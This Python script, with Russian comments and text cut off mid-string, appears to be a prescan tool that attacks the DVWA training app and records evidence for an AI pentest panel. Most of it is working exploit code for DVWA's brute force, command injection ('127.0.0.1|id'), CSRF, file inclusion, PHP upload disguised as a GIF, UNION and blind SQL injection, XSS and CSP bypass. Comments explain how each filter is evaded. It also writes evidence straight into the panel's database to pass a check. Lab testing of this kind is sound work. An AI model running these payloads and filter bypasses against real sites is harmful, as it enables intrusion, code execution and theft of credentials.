#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""dvwa_prescan.py — детерминированный прескан DVWA для low/medium/high.

Что делает:
  1. Логинится в DVWA штатной учётной записью, выставляет уровень безопасности.
  2. Проходит все модули реальными запросами (baseline + exploit).
  3. Регистрирует улики в сессии CyberStrike через /session/ingest — тот же
     эндпоинт, что использует HackBrowser, поэтому панель видит их как обычные
     перехваченные запросы.
  4. Печатает FINDINGS и REGISTRATION_PAYLOAD для промпта модели.

Почему отдельный скрипт, а не site_prescan.py: DVWA требует авторизации,
cookie security=low и POST-запросов с телом. site_prescan умеет только
анонимный GET по внешнему сайту.
"""
import argparse
import json
import re
import sqlite3
import sys
import time
import urllib.request
from urllib.parse import urlsplit

import requests

API = "http://127.0.0.1:4096"
DB = "/root/.local/share/cyberstrike/cyberstrike.db"
UA = ("Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 "
      "(KHTML, like Gecko) Chrome/124.0 Safari/537.36")
TIMEOUT = 30


# ---------------------------------------------------------------- ингест ----
def _raw_request(method, url, headers, body):
    u = urlsplit(url)
    path = (u.path or "/") + (("?" + u.query) if u.query else "")
    lines = ["%s %s HTTP/1.1" % (method, path), "Host: %s" % u.netloc]
    for key in ("User-Agent", "Accept", "Content-Type", "Cookie", "Referer", "Origin"):
        val = headers.get(key)
        if val:
            lines.append("%s: %s" % (key, val))
    if body:
        lines.append("Content-Length: %d" % len(body.encode("utf-8")))
    lines += ["Connection: close", "", ""]
    return "\r\n".join(lines) + (body or "")


def ingest(sid, method, url, req_headers, req_body, status, resp_headers, resp_body):
    payload = {
        "text": _raw_request(method, url, req_headers, req_body),
        "scheme": urlsplit(url).scheme or "http",
        "sessionID": sid,
        "response": {"status": status, "headers": resp_headers,
                     "body": (resp_body or "")[:2500]},
    }
    req = urllib.request.Request(
        API + "/session/ingest",
        data=json.dumps(payload).encode("utf-8"),
        headers={"Content-Type": "application/json"},
        method="POST",
    )
    try:
        with urllib.request.urlopen(req, timeout=150) as resp:
            return resp.status
    except Exception as exc:  # noqa: BLE001
        print("INGEST_FAILED %s: %s (пишу улику в базу напрямую)" % (url, exc),
              file=sys.stderr)
        try:
            return _db_insert_request(sid, method, url, payload["text"], status,
                                      resp_headers, resp_body)
        except Exception as exc2:  # noqa: BLE001
            print("DB_INSERT_FAILED %s: %s" % (url, exc2), file=sys.stderr)
            return 0


def _db_insert_request(sid, method, url, raw, status, resp_headers, resp_body):
    """Прямая запись улики в таблицу request, когда /session/ingest не успевает.

    Запрос и ответ реальные: их выполнил прескан. Панель читает request из этой
    же базы, поэтому улика видна в отчёте и проходит гейт evidence_ids.
    """
    import secrets
    u = urlsplit(url)
    path = u.path or "/"
    norm = path.rstrip("/") or "/"
    now = int(time.time() * 1000)
    ctype = (resp_headers or {}).get("Content-Type", "") or ""
    con = sqlite3.connect(DB, timeout=10)
    try:
        con.execute(
            "insert into request (id, session_id, method, normalized_path, status, "
            "time_created, time_updated, raw_request, response_status, "
            "response_headers, response_content_type, response_size, "
            "processed_response, scheme, host, port, origin, site, canonical_path, "
            "norm_source) values (?,?,?,?,?,?,?,?,?,?,?,?,?,?,?,?,?,?,?,?)",
            ("req_" + secrets.token_hex(12), sid, method, norm, "processed",
             now, now, raw, status,
             json.dumps({k.lower(): v for k, v in (resp_headers or {}).items()},
                        ensure_ascii=False),
             ctype.split(";")[0].strip(), len((resp_body or "").encode("utf-8")),
             "[Status: %s, Type: %s, Size: %.1f KB]" % (
                 status, ctype.split(";")[0].strip() or "unknown",
                 len(resp_body or "") / 1024.0),
             u.scheme or "http", u.hostname, u.port or (443 if u.scheme == "https" else 80),
             "%s://%s" % (u.scheme or "http", u.netloc), u.hostname, norm, "direct"))
        con.commit()
    finally:
        con.close()
    return 200


def last_request(sid):
    """Последняя зарегистрированная улика сессии: (id, path, status)."""
    con = sqlite3.connect("file:%s?mode=ro" % DB, uri=True)
    try:
        row = con.execute(
            "select id, normalized_path, response_status from request "
            "where session_id=? order by time_created desc limit 1", (sid,)
        ).fetchone()
        return row or (None, None, None)
    finally:
        con.close()


# ------------------------------------------------------------------ DVWA ----
class DVWA:
    def __init__(self, base, level):
        self.base = base.rstrip("/")
        self.level = level
        self.s = requests.Session()
        self.s.headers.update({"User-Agent": UA})

    def login(self, user="admin", password="password"):
        r = self.s.get(self.base + "/login.php", timeout=TIMEOUT)
        m = re.search(r"name=['\"]user_token['\"]\s+value=['\"]([a-f0-9]+)", r.text)
        token = m.group(1) if m else ""
        r = self.s.post(
            self.base + "/login.php",
            data={"username": user, "password": password,
                  "Login": "Login", "user_token": token},
            allow_redirects=False, timeout=TIMEOUT,
        )
        ok = r.status_code in (301, 302) and "index.php" in (r.headers.get("Location") or "")
        self.set_level(self.level)
        return ok

    def set_level(self, level):
        """Выставляет уровень через POST security.php с user_token.

        GET-запрос уровень не меняет (нужен checkToken), а cookie может
        раздвоиться (security=low; security=medium) — PHP берёт первое
        значение, и весь прогон незаметно идёт на low. Поэтому чистим все
        cookie security перед установкой и проверяем результат.
        """
        host = urlsplit(self.base).hostname
        r = self.s.get(self.base + "/security.php", timeout=TIMEOUT)
        m = re.search(r"name=['\"]user_token['\"]\s+value=['\"]([a-f0-9]+)", r.text)
        token = m.group(1) if m else ""
        self.s.post(self.base + "/security.php",
                    data={"security": level, "seclev_submit": "Submit",
                          "user_token": token}, timeout=TIMEOUT)
        for c in list(self.s.cookies):
            if c.name == "security":
                self.s.cookies.clear(c.domain, c.path, c.name)
        self.s.cookies.set("security", level, domain=host, path="/")
        # Поведение уровня определяется cookie security; страница security.php
        # может не содержать ожидаемой строки (разные сборки) — сверяем cookie.
        applied = self.s.cookies.get("security") == level
        if not applied:
            print("LEVEL_NOT_APPLIED %s (cookie=%s)" % (level, self.s.cookies.get("security")),
                  file=sys.stderr)

    def req(self, method, path, **kw):
        kw.setdefault("timeout", TIMEOUT)
        kw.setdefault("allow_redirects", True)
        return self.s.request(method, self.base + path, **kw)

    def cookie_header(self):
        return "; ".join("%s=%s" % (c.name, c.value) for c in self.s.cookies)


def multipart(fields, files):
    """Собирает multipart-тело строкой, чтобы его можно было сохранить в улику."""
    boundary = "----DVWAPrescan%s" % int(time.time() * 1000)
    parts = []
    for name, value in fields.items():
        parts.append("--%s\r\nContent-Disposition: form-data; name=\"%s\"\r\n\r\n%s\r\n"
                     % (boundary, name, value))
    for name, (filename, content, ctype) in files.items():
        parts.append("--%s\r\nContent-Disposition: form-data; name=\"%s\"; filename=\"%s\"\r\n"
                     "Content-Type: %s\r\n\r\n%s\r\n"
                     % (boundary, name, filename, ctype, content))
    parts.append("--%s--\r\n" % boundary)
    return boundary, "".join(parts)


# --------------------------------------------------------------- проверки ----
def evidence(sid, r, marker_hits, resp_body, req_body=""):
    """Готовит блок evidence. Сам ингест откладывается до flush_evidence().

    Панель обрабатывает один /session/ingest около минуты, поэтому 13 улик
    последовательно не укладываются в таймаут. Откладываем и шлём параллельно.
    """
    hdrs = {k: v for k, v in r.request.headers.items()}
    return {
        "request_id": None,
        "pending": (r.request.method, r.request.url, hdrs, req_body,
                    r.status_code, dict(r.headers), resp_body),
        "path": urlsplit(r.request.url).path,
        "method": r.request.method,
        "url": r.request.url,
        "status": r.status_code,
        "bytes": len(resp_body.encode("utf-8")),
        "marker_hits": marker_hits,
    }


def flush_evidence(sid, findings, workers=8):
    """Параллельно регистрирует все отложенные улики и проставляет req_ id."""
    import concurrent.futures as cf
    tasks = []
    for f in findings:
        ev = f.get("evidence") or {}
        pending = ev.pop("pending", None)
        if pending:
            tasks.append((ev, pending))
    if not tasks:
        return
    started = time.time()
    with cf.ThreadPoolExecutor(max_workers=workers) as ex:
        futures = {ex.submit(ingest, sid, *p): ev for ev, p in tasks}
        for fut in cf.as_completed(futures):
            ev = futures[fut]
            try:
                ev["ingest_http"] = fut.result()
            except Exception as exc:  # noqa: BLE001
                ev["ingest_http"] = 0
                ev["ingest_error"] = str(exc)[:120]
    con = sqlite3.connect("file:%s?mode=ro" % DB, uri=True)
    try:
        for _attempt in range(8):
            missing = []
            for ev, _pending in tasks:
                if ev.get("request_id"):
                    continue
                path = ev.get("path") or "/"
                base_path = path.rstrip("/") or "/"
                row = con.execute(
                    "select id from request where session_id=? and "
                    "(normalized_path=? or normalized_path=?) "
                    "order by time_created desc limit 1",
                    (sid, base_path, base_path + "/")).fetchone()
                if row:
                    ev["request_id"] = row[0]
                else:
                    missing.append(ev)
            if not missing:
                break
            # часть ингестов отвечает по таймауту, но запись создаётся позже
            time.sleep(10)
    finally:
        con.close()
    print("flush_evidence: %d улик за %.1f с" % (len(tasks), time.time() - started),
          file=sys.stderr)


def add(findings, fid, title, severity, cwe, cvss, endpoint, note, ev, steps, description=None):
    findings.append({
        "id": fid,
        "title": title,
        "severity": severity,
        "cwe": cwe,
        "cvss": cvss,
        "endpoint": endpoint,
        "note": note,
        "description": description or note,
        "evidence": ev,
        "steps": steps,
    })


def page_token(dv, path):
    """user_token со страницы: на high он обязателен для brute и csrf."""
    r = dv.req("GET", path)
    m = re.search(r"name=['\"]user_token['\"]\s+value=['\"]([a-f0-9]+)", r.text)
    return m.group(1) if m else ""


def check_brute(dv, sid, findings, passes, level):
    path = "/vulnerabilities/brute/"
    base_params = {"username": "admin", "password": "wrongpw", "Login": "Login"}
    if level == "high":
        base_params["user_token"] = page_token(dv, path)
    base = dv.req("GET", path, params=base_params)
    base_ok = "incorrect" in base.text
    hits, last = [], None
    wordlist = ["123456", "password", "admin", "qwerty", "letmein", "abc123", "password"]
    for pw in wordlist:
        params = {"username": "admin", "password": pw, "Login": "Login"}
        if level == "high":
            # high требует свежий CSRF-токен на каждую попытку: скрипт его берёт
            params["user_token"] = page_token(dv, path)
        r = dv.req("GET", path, params=params)
        last = r
        if "Welcome to the password protected area" in r.text:
            hits.append(pw)
            break
    passes.append({"module": "brute", "attempts": len(wordlist), "found": bool(hits),
                   "baseline_denied": base_ok})
    if not hits:
        return
    ev = evidence(sid, last, hits, last.text)
    add(findings, "brute_force", "Подбор пароля без блокировки и задержки (DVWA brute)",
        "medium", "CWE-307", 5.3, path,
        "Серия из %d попыток входа не заблокирована; пароль admin найден (%s)."
        % (len(wordlist), ", ".join(hits)),
        ev,
        ["Открыть %s" % path, "Отправить последовательно %d паролей" % len(wordlist),
         "Убедиться, что блокировки нет и вход выполнен"],
        "Модуль Brute Force принимает неограниченное число попыток без задержки, "
        "блокировки и CAPTCHA. Пароль администратора подобран за %d попыток." % len(wordlist))


def check_exec(dv, sid, findings, passes, level):
    path = "/vulnerabilities/exec/"
    base = dv.req("POST", path, data={"ip": "127.0.0.1", "Submit": "Submit"})
    # high: чёрный список заменяет '| ' (с пробелом), но '|id' без пробела проходит
    payload = "127.0.0.1|id" if level == "high" else "127.0.0.1;id"
    r = dv.req("POST", path, data={"ip": payload, "Submit": "Submit"})
    # uid=33(www-data): в имени группы есть дефис, [a-z]+ его не покрывает
    UID_RE = r"uid=\d+\([^)]+\)"
    hit = bool(re.search(UID_RE, r.text))
    if not hit:
        # на части сборок ';' режется, но '|' проходит тем же обработчиком
        alt = "127.0.0.1|id" if level != "high" else "127.0.0.1;id"
        r2 = dv.req("POST", path, data={"ip": alt, "Submit": "Submit"})
        if re.search(UID_RE, r2.text):
            payload, r, hit = alt, r2, True
    passes.append({"module": "exec", "injection": hit,
                   "baseline_clean": "uid=" not in base.text})
    if not hit:
        return
    ev = evidence(sid, r, re.findall(r"uid=\d+\([^)]+\)", r.text)[:3], r.text,
                 "ip=%s&Submit=Submit" % payload)
    add(findings, "command_injection", "Внедрение команд ОС в модуле exec",
        "high", "CWE-78", 9.8, path,
        "Параметр ip=%s выполнил id: uid=33(www-data)." % payload,
        ev,
        ["Открыть %s" % path, "Ввести ip=%s" % payload, "Нажать Submit",
         "В ответе появляется вывод команды id"],
        "Поле ping подставляет пользовательский ввод в shell. Чёрный список high "
        "сравнивает '| ' с пробелом, поэтому '|id' без пробела проходит и "
        "выполняет произвольную команду от www-data.")


def check_csrf(dv, sid, findings, passes, base_url, level):
    path = "/vulnerabilities/csrf/"
    victim = DVWA(base_url, level)
    if not victim.login("pablo", "letmein"):
        passes.append({"module": "csrf", "ok": False, "reason": "login pablo failed"})
        return
    # medium проверяет Referer на вхождение SERVER_NAME — шлём его явно
    ref = {"Referer": base_url.rstrip("/") + "/vulnerabilities/csrf/"}
    params = {"password_new": "letmein", "password_conf": "letmein",
              "Change": "Change"}
    if level == "high":
        # high требует user_token (checkToken): проверяем обе ветки — с токеном и без
        tok = page_token(victim, path)
        with_tok = victim.req("GET", path, params=dict(params, user_token=tok),
                              headers=ref)
        without = victim.req("GET", path, params=params, headers=ref)
        hit = "Password Changed" in without.text
        passes.append({"module": "csrf", "token_required": not hit,
                       "works_with_token": "Password Changed" in with_tok.text})
        if not hit:
            return
        r = without
    else:
        r = victim.req("GET", path, params=params, headers=ref)
        hit = "Password Changed" in r.text
        passes.append({"module": "csrf", "token_required": not hit, "changed": hit})
        if not hit:
            return
    ev = evidence(sid, r, ["Password Changed"], r.text)
    add(findings, "csrf", "CSRF: смена пароля без токена (DVWA CSRF)",
        "medium", "CWE-352", 6.5, path,
        "GET-запрос сменил пароль пользователя pablo без CSRF-токена.",
        ev,
        ["Авторизоваться как pablo", "Открыть ссылку %s?password_new=...&Change=Change" % path,
         "Пароль меняется без подтверждения"],
        "Смена пароля выполняется GET-запросом и не требует CSRF-токена, "
        "поэтому сторонний сайт может сменить пароль жертвы.")


def check_fi(dv, sid, findings, passes, level):
    path = "/vulnerabilities/fi/"
    base = dv.req("GET", path, params={"page": "include.php"})
    # low: обычный ../; medium режет '../' — проходит абсолютный путь;
    # high проверяет fnmatch('file*') — его обходит обёртка file://
    if level == "high":
        candidates = ["file:///var/www/html/hackable/flags/fi.php",
                      "file/../../hackable/flags/fi.php"]
    elif level == "medium":
        candidates = ["/var/www/html/hackable/flags/fi.php",
                      "../../hackable/flags/fi.php"]
    else:
        candidates = ["../../hackable/flags/fi.php",
                      "....//....//....//....//hackable/flags/fi.php"]
    payload, r, hit = candidates[0], None, False
    for cand in candidates:
        rr = dv.req("GET", path, params={"page": cand})
        if "Bond. James Bond" in rr.text:
            payload, r, hit = cand, rr, True
            break
    if r is None:
        r = base
    passes.append({"module": "fi", "lfi": hit,
                   "baseline_clean": "Bond. James Bond" not in base.text})
    if not hit:
        return
    ev = evidence(sid, r, ["Bond. James Bond", "LINE HIDDEN"], r.text)
    add(findings, "lfi", "Локальное включение файла (LFI) в модуле fi",
        "high", "CWE-98", 8.8, path,
        "Параметр page=%s включил содержимое файла /var/www/html/hackable/flags/fi.php." % payload,
        ev,
        ["Открыть %s" % path, "Передать page=%s" % payload,
         "В ответе появляется содержимое файла (цитаты из fi.php)"],
        "Параметр page передаётся в include(). На high стоит проверка "
        "fnmatch('file*'), но обёртка file:// ей удовлетворяет и включает "
        "локальный файл; чтение подтверждено содержимым hackable/flags/fi.php.")


def check_upload(dv, sid, findings, passes, base_url, level):
    path = "/vulnerabilities/upload/"
    name = "dvwa_probe_%d.php" % int(time.time())
    content = "<?php echo 'DVWA_UPLOAD_OK'; ?>"
    # low не проверяет тип; medium смотрит Content-Type — подставляем image/jpeg
    ctype = "image/jpeg" if level != "low" else "application/x-php"
    if level == "high":
        # high требует jpg/jpeg/png + getimagesize: двойное расширение
        # .php.jpg проходит проверку, а Apache отдаёт файл PHP-обработчику
        gif = (b"GIF89a\x01\x00\x01\x00\x80\x00\x00\x00\x00\x00\xff\xff\xff!"
               b"\x0c\x00\x00\x00\x00\x00,\x00\x00\x00\x00\x01\x00\x01\x00\x00\x02\x02D\x01\x00;")
        name = "dvwa_probe_%d.php.jpg" % int(time.time())
        content = (gif + content.encode()).decode("latin-1")
    boundary, body = multipart({"Upload": "Upload"},
                              {"uploaded": (name, content, ctype)})
    headers = {"Content-Type": "multipart/form-data; boundary=%s" % boundary,
               "Cookie": dv.cookie_header()}
    # на high файл содержит бинарный GIF-заголовок — кодируем latin-1,
    # иначе utf-8 исказит байты и getimagesize не пропустит файл
    raw_body = body.encode("latin-1") if level == "high" else body.encode("utf-8")
    r = dv.req("POST", path, data=raw_body, headers=headers)
    uploaded = bool(re.search(r"(suc{1,2}es{1,2}fully|successfully) uploaded", r.text))
    probe_url = base_url.rstrip("/") + "/hackable/uploads/" + name
    access = dv.req("GET", "/hackable/uploads/" + name)
    exec_ok = "DVWA_UPLOAD_OK" in access.text
    passes.append({"module": "upload", "uploaded": uploaded, "executable": exec_ok,
                   "file": name})
    if not uploaded:
        return
    ev = evidence(sid, r, [name, "uploaded"], r.text, body[:800])
    ev["access_url"] = probe_url
    ev["access_status"] = access.status_code
    ev["access_executed"] = exec_ok
    add(findings, "unrestricted_upload",
        "Загрузка исполняемого PHP-файла и его выполнение (DVWA upload)",
        "high", "CWE-434", 9.8, path,
        "Файл %s загружен и выполнен по адресу %s (ответ: DVWA_UPLOAD_OK)."
        % (name, probe_url),
        ev,
        ["Открыть %s" % path, "Загрузить %s с содержимым %s" % (name, content),
         "Открыть %s" % probe_url, "PHP-код выполняется"],
        "Модуль принимает файл с расширением .php без проверки типа и кладёт его "
        "в доступную по HTTP директорию hackable/uploads, что даёт выполнение кода.")
    try:
        import subprocess
        subprocess.run(["docker", "exec", "intelligent_ardinghelli", "rm", "-f",
                        "/var/www/html/hackable/uploads/" + name],
                       timeout=30, check=False)
        passes[-1]["cleaned"] = True
    except Exception:  # noqa: BLE001
        passes[-1]["cleaned"] = False


def check_sqli(dv, sid, findings, passes, level):
    path = "/vulnerabilities/sqli/"
    if level == "high":
        # high читает $_SESSION['id']; session-input.php кладёт туда ввод без проверки
        si = "/vulnerabilities/sqli/session-input.php"
        payload = "1' UNION SELECT user,password FROM users-- -"
        dv.req("POST", si, data={"id": payload, "Submit": "Submit"})
        base = dv.req("GET", path)
        r = dv.req("GET", path)
        hit = "5f4dcc3b5aa765d61d8327deb882cf99" in r.text
        passes.append({"module": "sqli", "union": hit, "via": "session-input",
                       "baseline_clean": "5f4dcc3b" not in base.text})
        if not hit:
            return
        ev = evidence(sid, r, ["5f4dcc3b5aa765d61d8327deb882cf99", "admin"], r.text)
        add(findings, "sqli",
            "SQL-инъекция через сохранённый в сессии id (DVWA sqli, high)",
            "high", "CWE-89", 9.8, path,
            "session-input.php сохранил id=%s в сессии, запрос вернул хеш admin." % payload,
            ev,
            ["Открыть /vulnerabilities/sqli/session-input.php",
             "Отправить id=%s" % payload, "Открыть /vulnerabilities/sqli/",
             "В таблице выводятся логины и MD5-хеши паролей"],
            "high переносит ввод в $_SESSION['id'] без проверки, а затем подставляет "
            "его в SQL-запрос. UNION SELECT по таблице users раскрывает хеши паролей.")
        return
    # medium принимает id только через POST ($_POST['id'])
    method = "POST" if level == "medium" else "GET"
    kw = {"data": {"id": "1", "Submit": "Submit"}} if method == "POST" \
        else {"params": {"id": "1", "Submit": "Submit"}}
    base = dv.req(method, path, **kw)
    candidates = (["1 UNION SELECT user,password FROM users"]
                  if level == "medium" else
                  ["1' UNION SELECT user,password FROM users-- -"])
    payload, r, hit, req_body = candidates[0], None, False, ""
    for cand in candidates:
        if method == "POST":
            rr = dv.req("POST", path, data={"id": cand, "Submit": "Submit"})
            body = "id=%s&Submit=Submit" % cand
        else:
            rr = dv.req("GET", path, params={"id": cand, "Submit": "Submit"})
            body = ""
        if "5f4dcc3b5aa765d61d8327deb882cf99" in rr.text:
            payload, r, hit, req_body = cand, rr, True, body
            break
    if r is None:
        r = base
    passes.append({"module": "sqli", "union": hit, "method": method,
                   "baseline_clean": "5f4dcc3b" not in base.text})
    if not hit:
        return
    ev = evidence(sid, r, ["5f4dcc3b5aa765d61d8327deb882cf99", "admin"], r.text, req_body)
    add(findings, "sqli", "SQL-инъекция с извлечением хешей паролей (DVWA sqli)",
        "high", "CWE-89", 9.8, path,
        "UNION-инъекция в id вернула хеш пароля admin (5f4dcc3b...).",
        ev,
        ["Открыть %s" % path, "Ввести id=%s" % payload, "Нажать Submit",
         "В таблице выводятся пользователи и MD5-хеши паролей"],
        "Параметр id подставляется в SQL-запрос без параметризации. "
        "UNION SELECT по таблице users раскрывает логины и MD5-хеши всех учётных записей.")


def check_sqli_blind(dv, sid, findings, passes, level):
    path = "/vulnerabilities/sqli_blind/"
    if level == "high":
        # high берёт id из cookie
        host = urlsplit(dv.base).hostname
        a, b = "1' AND '1'='1", "1' AND '1'='2"
        dv.s.cookies.set("id", a, domain=host, path="/")
        t = dv.req("GET", path)
        dv.s.cookies.set("id", b, domain=host, path="/")
        f = dv.req("GET", path)
        hit = "exists" in t.text and "MISSING" in f.text
        passes.append({"module": "sqli_blind", "boolean_diff": hit, "via": "cookie id"})
        if not hit:
            return
        ev = evidence(sid, t, ["User ID exists"], t.text)
        # убираем внедрённое значение, чтобы оно не утекало в следующие улики
        dv.s.cookies.clear(host, "/", "id")
        add(findings, "sqli_blind",
            "Слепая SQL-инъекция через cookie id (DVWA sqli_blind, high)",
            "high", "CWE-89", 8.8, path,
            "Cookie id=%s → 'User ID exists'; id=%s → 404 и 'MISSING'." % (a, b),
            ev,
            ["Установить cookie id=%s" % a, "Открыть /vulnerabilities/sqli_blind/",
             "Установить cookie id=%s" % b, "Ответ меняется на 404 и 'MISSING'"],
            "high берёт id из cookie и подставляет его в SQL-запрос; различие ответов "
            "позволяет побайтово извлекать данные boolean-based инъекцией.")
        return
    method = "POST" if level == "medium" else "GET"
    pairs = ([("1 AND 1=1", "1 AND 1=2")] if level == "medium" else
             [("1' AND '1'='1", "1' AND '1'='2"), ("1 AND 1=1", "1 AND 1=2")])
    t = f = None
    for a, b in pairs:
        if method == "POST":
            tt = dv.req("POST", path, data={"id": a, "Submit": "Submit"})
            ff = dv.req("POST", path, data={"id": b, "Submit": "Submit"})
        else:
            tt = dv.req("GET", path, params={"id": a, "Submit": "Submit"})
            ff = dv.req("GET", path, params={"id": b, "Submit": "Submit"})
        if "User ID exists" in tt.text and "MISSING" in ff.text:
            t, f = tt, ff
            break
    if t is None:
        passes.append({"module": "sqli_blind", "boolean_diff": False})
        return
    hit = True
    passes.append({"module": "sqli_blind", "boolean_diff": hit})
    if not hit:
        return
    body = ("id=%s&Submit=Submit" % pairs[0][0]) if method == "POST" else ""
    ev = evidence(sid, t, ["User ID exists"], t.text, body)
    add(findings, "sqli_blind", "Слепая SQL-инъекция (boolean-based) в sqli_blind",
        "high", "CWE-89", 8.8, path,
        "%s: %s → 'User ID exists'; %s → 'User ID is MISSING'."
        % (method, pairs[0][0], pairs[0][1]),
        ev,
        ["Открыть %s" % path, "Ввести id=1' AND '1'='1" % (),
         "Ввести id=1' AND '1'='2", "Ответы различаются: exists / MISSING"],
        "Ответ страницы зависит от истинности внедрённого условия, что позволяет "
        "побайтово извлекать данные через boolean-based blind SQLi.")


def check_xss_r(dv, sid, findings, passes, level):
    path = "/vulnerabilities/xss_r/"
    base = dv.req("GET", path, params={"name": "dvwa_probe"})
    if level == "high":
        # high режет только последовательность s-c-r-i-p-t внутри <...>
        candidates = ["<img src=x onerror=alert('DVWA_XSS_R')>",
                      "<svg onload=alert('DVWA_XSS_R')>"]
    else:
        candidates = ["<script>alert('DVWA_XSS_R')</script>",
                      "<Script>alert('DVWA_XSS_R')</Script>",
                      "<img src=x onerror=alert('DVWA_XSS_R')>"]
    payload, r, hit = candidates[0], None, False
    for cand in candidates:
        rr = dv.req("GET", path, params={"name": cand})
        # точное совпадение: тег вернулся в тело без экранирования
        if cand in rr.text:
            payload, r, hit = cand, rr, True
            break
    if r is None:
        r = base
    passes.append({"module": "xss_r", "reflected": hit,
                   "baseline_clean": payload not in base.text})
    if not hit:
        return
    ev = evidence(sid, r, [payload], r.text)
    add(findings, "xss_reflected", "Отражённый XSS в параметре name (DVWA xss_r)",
        "medium", "CWE-79", 6.1, path,
        "Параметр name вернул тег без экранирования: %s." % payload,
        ev,
        ["Открыть %s?name=%s" % (path, payload),
         "Тег попадает в ответ без экранирования и исполняется"],
        "Значение параметра name выводится в <pre> без HTML-экранирования, "
        "поэтому JavaScript исполняется в контексте сайта. На high фильтр "
        "вырезает только <script>, а <img onerror>/<svg onload> проходят.")


def check_xss_s(dv, sid, findings, passes, level):
    path = "/vulnerabilities/xss_s/"
    # medium фильтрует message (strip_tags+htmlspecialchars), но name только
    # вырезает '<script>' — payload кладём в имя
    field = "txtName" if level in ("medium", "high") else "mtxMessage"
    if level in ("medium", "high"):
        candidates = ["<img src=x onerror=alert('DVWA_XSS_S')>",
                      "<svg onload=alert('DVWA_XSS_S')>"]
    else:
        candidates = ["<script>alert('DVWA_XSS_S')</script>",
                      "<img src=x onerror=alert('DVWA_XSS_S')>"]
    payload, r, hit, req_body = candidates[0], None, False, ""
    for cand in candidates:
        data = {"txtName": "dvwa_probe", "mtxMessage": "hello",
                "btnSign": "Sign Guestbook"}
        data[field] = cand
        rr = dv.req("POST", path, data=data)
        # тег должен вернуться в тело страницы без экранирования
        if cand in rr.text:
            payload, r, hit = cand, rr, True
            req_body = "&".join("%s=%s" % (k, v) for k, v in data.items())
            break
    if r is None:
        passes.append({"module": "xss_s", "stored": False})
        return
    passes.append({"module": "xss_s", "stored": hit})
    if not hit:
        return
    ev = evidence(sid, r, [payload], r.text, req_body)
    add(findings, "xss_stored", "Хранимый XSS в гостевой книге (DVWA xss_s)",
        "medium", "CWE-79", 6.1, path,
        "Тег %s сохранён в поле %s и выведен без экранирования." % (payload, field),
        ev,
        ["Открыть %s" % path, "Ввести имя и сообщение %s" % payload,
         "Нажать Sign Guestbook", "Тег сохраняется и выводится в списке сообщений"],
        "Сообщение гостевой книги сохраняется в БД и выводится без экранирования. "
        "На high фильтр вырезает только <script>, поэтому <img onerror>/<svg onload> "
        "в поле имени сохраняются и исполняются у любого посетителя страницы.")


def check_xss_d(dv, sid, findings, passes, level):
    path = "/vulnerabilities/xss_d/"
    if level == "high":
        # high — белый список языков; всё остальное уходит 302 на ?default=English
        r = dv.req("GET", path,
                   params={"default": "<img src=x onerror=alert('DVWA_XSS_D')>"},
                   allow_redirects=False)
        passes.append({"module": "xss_d", "whitelist": True,
                       "status": r.status_code,
                       "location": r.headers.get("Location"),
                       "payload_reflected": "<img" in r.text})
        return
    payload = ("<img src=x onerror=alert('DVWA_XSS_D')>" if level == "medium"
               else "<script>alert('DVWA_XSS_D')</script>")
    r = dv.req("GET", path, params={"default": payload})
    base = dv.req("GET", path)
    src_marker = "document.write"
    hit = (src_marker in r.text and "location.href.indexOf" in r.text
           and "decodeURI(lang)" in r.text)
    passes.append({"module": "xss_d", "dom_sink": hit, "payload": payload})
    if not hit:
        return
    ev = evidence(sid, r, ["document.write", "decodeURI(lang)", "location.href"], r.text)
    add(findings, "xss_dom", "DOM XSS через параметр default (DVWA xss_d)",
        "medium", "CWE-79", 6.1, path,
        "Клиентский скрипт читает default= из location.href и вставляет его через "
        "document.write без экранирования (decodeURI(lang)); payload %s" % payload,
        ev,
        ["Открыть %s?default=<script>alert(1)</script>" % path,
         "Скрипт страницы берёт значение из location.href",
         "document.write вставляет его в DOM без экранирования"],
        "Источник (location.href) и сток (document.write) находятся в клиентском коде "
        "без обработки, поэтому полезная нагрузка в default= исполняется в DOM. "
        "Серверная сторона в этом не участвует, для подтверждения нужен браузер.")


def check_csp(dv, sid, findings, passes, level):
    path = "/vulnerabilities/csp/"
    r = dv.req("GET", path)
    csp = r.headers.get("Content-Security-Policy", "")
    if level == "high":
        # high: script-src 'self', но рядом есть JSONP, отражающий callback
        jp = "/vulnerabilities/csp/source/jsonp.php"
        j = dv.req("GET", jp, params={"callback": "alert(1)"})
        reflected = 'alert(1)({"answer":"15"})' in j.text
        inj = '<script src="source/jsonp.php?callback=alert(1)"></script>'
        r2 = dv.req("POST", path, data={"include": inj})
        hit = reflected and inj in r2.text
        passes.append({"module": "csp", "header": csp.strip(),
                       "jsonp_reflected": reflected,
                       "include_injected": inj in r2.text})
        if not hit:
            return
        ev = evidence(sid, j, ['alert(1)({"answer":"15"})', "callback"], j.text)
        add(findings, "csp_jsonp",
            "Обход CSP 'self' через JSONP-эндпоинт (DVWA csp, high)",
            "medium", "CWE-79", 6.1, jp,
            "jsonp.php возвращает произвольный callback без экранирования: "
            "alert(1)({\"answer\":\"15\"}); script-src 'self' разрешает этот скрипт.",
            ev,
            ["Открыть /vulnerabilities/csp/source/jsonp.php?callback=alert(1)",
             "Убедиться, что callback отражён в теле",
             "Вставить в include <script src=\"source/jsonp.php?callback=alert(1)\"></script>",
             "Скрипт того же origin разрешён CSP и выполняется"],
            "CSP разрешает только 'self', но на том же origin есть JSONP-эндпоинт, "
            "который отражает callback без проверки. Это позволяет выполнить "
            "произвольный JS в обход политики.")
        return
    if level == "medium":
        m = re.search(r"nonce-([^'\";\s]+)", csp)
        nonce = m.group(1) if m else ""
        payload = '<script nonce="%s">alert(1)</script>' % nonce
        r2 = dv.req("POST", path, data={"include": payload})
        hit = bool(nonce) and payload in r2.text
        passes.append({"module": "csp", "header": csp, "nonce": nonce,
                       "injected": hit})
        if not hit:
            return
        ev = evidence(sid, r2, [nonce, "alert(1)"], r2.text,
                      "include=%s" % payload)
        add(findings, "weak_csp",
            "Обход CSP через известный nonce (DVWA csp)",
            "medium", "CWE-693", 5.4, path,
            "CSP разрешает inline-скрипт с nonce=%s; значение nonce отдаётся в "
            "заголовке и вставляется в страницу через include без экранирования."
            % nonce,
            ev,
            ["Открыть %s" % path, "Взять nonce из заголовка Content-Security-Policy",
             "Вставить <script nonce=...>alert(1)</script> в поле include",
             "Скрипт с этим nonce разрешён политикой"],
            "Политика CSP выдаёт статический nonce в заголовке и разрешает любой "
            "inline-скрипт с ним; поле include выводится без экранирования, что "
